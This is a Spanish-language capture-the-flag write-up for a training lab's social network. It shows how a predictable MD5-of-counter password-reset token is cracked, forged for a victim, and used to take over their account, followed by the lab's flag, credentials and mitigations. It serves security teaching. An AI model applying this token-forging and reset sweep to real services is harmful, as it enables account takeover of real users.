![Origen](https://img.shields.io/badge/Origen-Curso%20Empresa-blueviolet)
![Plataforma](https://img.shields.io/badge/Plataforma-softwareseguro.com.ar-informational)
![Módulo](https://img.shields.io/badge/M%C3%B3dulo-III%20Sesiones-blue)
![Objetivo](https://img.shields.io/badge/Objetivo-7%20Lab%20Snow%20Storm-green)
![Categoría](https://img.shields.io/badge/Vulnerabilidad-Reset%20Token%20Predecible%20%2F%20Account%20Takeover-critical)

# ❄️ Objetivo 7 — Laboratorio "Snow Storm" (Token de recuperación predecible → Account Takeover)

> ℹ️ **Nota:** Entrega del **Módulo III** del curso de ciberseguridad pagado por la empresa en la plataforma [softwareseguro.com.ar](https://courses.softwareseguro.com.ar).

---

## 🧠 Enunciado

> El usuario **"Juan Perez"** te está molestando en la red social **SnowStorm**. **Cambiá su nombre a "Soy un idiota"** y obtendrás el hash.
> Tu usuario: `carlos.ruiz@hacklab.com` · Clave: `C4rl0s!Ru1z2024$`

---

## 🔍 Análisis

SnowStorm es una red social (feed de publicaciones). Como `carlos` puedo publicar, comentar y **editar mi perfil** (Nombre, Apellido, País).

| Endpoint | Qué hace |
|---|---|
| `POST /api/login/` | `{username, password}` → sesión (cookie HttpOnly). No es SQLi (el password se valida aparte). |
| `POST /api/user/update/` | `{nombre, apellido, pais}` → edita el perfil **del usuario de la sesión**. |
| `POST /api/register/` | alta de cuenta (email único; email duplicado → 500). |
| `POST /api/forgot/` | `{email}` → envía email de recuperación. **Enumera usuarios** ("Enlace enviado" vs "Usuario no existente"). |
| `GET /api/posts/` | feed; expone `author` y `author_email` de todos (así obtengo `juan.perez@hacklab.com`). |

### El update NO es IDOR
Probé targetear a Juan en `/api/user/update/` por **body** (`id`, `user_id`, `usuario`, `email`, `id_usuario`…), **query string** y **path**: todos ignorados, siempre edita al usuario de la sesión. 👉 **Para cambiar el nombre de Juan hay que tener la sesión de Juan.**

### La falla: token de recuperación predecible
Al pedir recuperación, el email trae un enlace **`/recovery?t=<token>`**. Analizando el token:

- Es un **hash MD5** (32 hex).
- Es el **`MD5` de un número entero pequeño y consecutivo** (un contador/ID interno), **no atado al usuario**, **sin expiración** y **reutilizable**.

Es exactamente la "recuperación de contraseña mal hecha" del Módulo III (token **no aleatorio, predecible, de un solo uso vencido**).

---

## 💥 Explotación (Account Takeover)

**1) Obtener el número del contador** con una cuenta control que yo controle:
- Registro `snowtestNNN@yopmail.com` y pido su recuperación.
- Leo el email en yopmail → token `25e2a30f44898b9f3e978b1786dcd85c`.
- Lo crackeo (es MD5 de un número): **`MD5(1729)`**. El contador está en ~1729.

```python
import hashlib
t="25e2a30f44898b9f3e978b1786dcd85c"
print(next(n for n in range(10**6) if hashlib.md5(str(n).encode()).hexdigest()==t))  # 1729
```

**2) Generar el token de la víctima.** Pido recuperación para `juan.perez@hacklab.com` justo después → su número es **consecutivo** al mío: **1730**. Su token = `MD5(1730)`.

**3) Resetear la clave de Juan** sin acceso a su email, usando el token forjado:

```http
POST /api/recovery/
{ "token": "<MD5(1730)>", "password": "NuevaClave!", "confirmPassword": "NuevaClave!" }
→ {"message": "Clave modificada exitosamente."}
```

> Si no se conoce el número exacto, se barren los `MD5(N)` aledaños (±200) contra `/recovery/?t=` hasta encontrar los tokens válidos.

**4) Entrar como Juan** (`login` con su email + la clave nueva) → **sesión de Juan**.

**5) Cambiar su nombre.** Ya con la sesión de Juan, el `update` edita **su** perfil. Detalle clave: el juez valida el **campo `nombre`** exactamente igual a `"Soy un idiota"` (no la concatenación nombre+apellido):

```http
POST /api/user/update/
{ "nombre": "Soy un idiota", "apellido": "x", "pais": "Argentina" }
```

---

## ✅ Resultado

Al volver a `/home/` con el nombre de Juan en "Soy un idiota", la app revela el hash.

| Dato | Valor |
|---|---|
| Vector | **Token de reset = `MD5(contador)`** → forjado → takeover de Juan → cambio de nombre |
| Token control | `MD5(1729)` · Token de Juan | `MD5(1730)` |
| **Flag** | `17968af07cf621117b36cfbc35b51361` |

Juez: **válido** → laboratorio **Resuelto** (solo ~8% lo resolvió). ✅

---

## 🔓 Vulnerabilidades

1. **Token de recuperación predecible** (`MD5` de un contador secuencial): se forja el de cualquier usuario sin acceso a su email.
2. **Token no atado al usuario, sin expiración y reutilizable** → account takeover total.
3. **Enumeración de usuarios** en `/api/forgot/` (respuestas distintas para email existente vs inexistente).

## 🛡️ Mitigación (Módulo III)

- **Token de reset aleatorio y largo** (p. ej. `secrets.token_urlsafe(32)`), **de un solo uso**, **ligado al usuario**, con **expiración corta** (15–30 min) e **invalidado tras usarse** o tras pedir uno nuevo.
- **Respuesta genérica** en "olvidé mi contraseña" (no revelar si el email existe) → evita enumeración.
- **Rate limiting** en `/forgot` y `/recovery`.
- **Invalidar las sesiones activas** al cambiar la contraseña.
- Autorización server-side en el update (ya lo hace: edita solo al usuario de la sesión).
